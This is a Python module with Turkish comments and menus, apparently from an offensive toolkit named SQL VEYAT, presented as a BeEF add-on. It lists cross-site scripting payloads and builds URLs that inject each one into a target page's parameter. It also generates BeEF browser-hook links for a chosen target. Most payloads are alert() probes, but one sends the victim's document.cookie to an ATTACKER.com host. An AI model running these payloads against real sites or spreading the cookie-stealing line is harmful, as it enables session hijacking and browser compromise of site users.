#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SQL VEYAT — BeEF modülü (V2.201.0).

XSS payload generator + hook linki. stdlib-only, pip yok.
"""

import html
import urllib.parse

# ═══════════════════════ XSS PAYLOAD'LARI ═══════════════════════
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "<body onload=alert('XSS')>",
    "<iframe src=javascript:alert('XSS')>",
    "<input onfocus=alert('XSS') autofocus>",
    "<select onfocus=alert('XSS') autofocus>",
    "<textarea onfocus=alert('XSS') autofocus>",
    "<keygen onfocus=alert('XSS') autofocus>",
    "<video><source onerror=\"alert('XSS')\">",
    "<audio src=x onerror=alert('XSS')>",
    "<details open ontoggle=alert('XSS')>",
    "<marquee onstart=alert('XSS')>",
    "<div onmouseover=alert('XSS')>hover</div>",
    "<script>document.location='http://ATTACKER.com/?c='+document.cookie</script>",
]

# ═══════════════════════ HOOK LİNKİ ═══════════════════════
def hook_linki_uret(hook_url, hedef):
    """BeEF hook linki üret."""
    return f"{hook_url}?hedef={urllib.parse.quote(hedef)}"

# ═══════════════════════ XSS TEST ═══════════════════════
def xss_test(url, param):
    """XSS payload'larını dene."""
    sonuclar = []
    for payload in XSS_PAYLOADS:
        test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
        sonuclar.append({
            "payload": payload,
            "url": test_url,
            "uzunluk": len(payload)
        })
    return sonuclar

# ═══════════════════════ MENÜ ═══════════════════════
def ekran(console):
    """Menü ekranı."""
    from rich.panel import Panel
    from rich.table import Table
    from rich import box

    while True:
        console.clear()
        metin = (
            "[bold #ff1744]🕷️ BEEF — XSS SALDIRILARI[/]\n\n"
            "  XSS payload generator + hook linki (stdlib-only)\n\n"
            "  [bold #ff1744][1][/]  XSS payload üret\n"
            "  [bold #ff1744][2][/]  Hook linki üret\n"
            "  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="BEEF", box=box.DOUBLE,
                            border_style="bold #ff1744", padding=(1, 2)))
        secim = console.input("[bold #ff1744]→[/] Seçim: ").strip()
        if secim == "0":
            return
        elif secim == "1":
            url = console.input("Hedef URL: ").strip()
            if not url:
                continue
            param = console.input("Parametre adı (varsayılan q): ").strip() or "q"
            sonuclar = xss_test(url, param)
            t = Table(box=box.SIMPLE_HEAVY, border_style="cyan")
            t.add_column("Payload")
            t.add_column("Uzunluk")
            for s in sonuclar[:10]:
                t.add_row(s["payload"][:60], str(s["uzunluk"]))
            console.print(Panel(t, title="XSS PAYLOAD'LARI", box=box.DOUBLE,
                                border_style="cyan", padding=(1, 2)))
            console.input("Enter...")
        elif secim == "2":
            hook_url = console.input("Hook URL (BeEF sunucusu): ").strip()
            if not hook_url:
                continue
            hedef = console.input("Hedef URL: ").strip()
            link = hook_linki_uret(hook_url, hedef)
            console.print(f"  [bold #00ff41]✔ Hook linki: {link}[/]")
            console.input("Enter...")
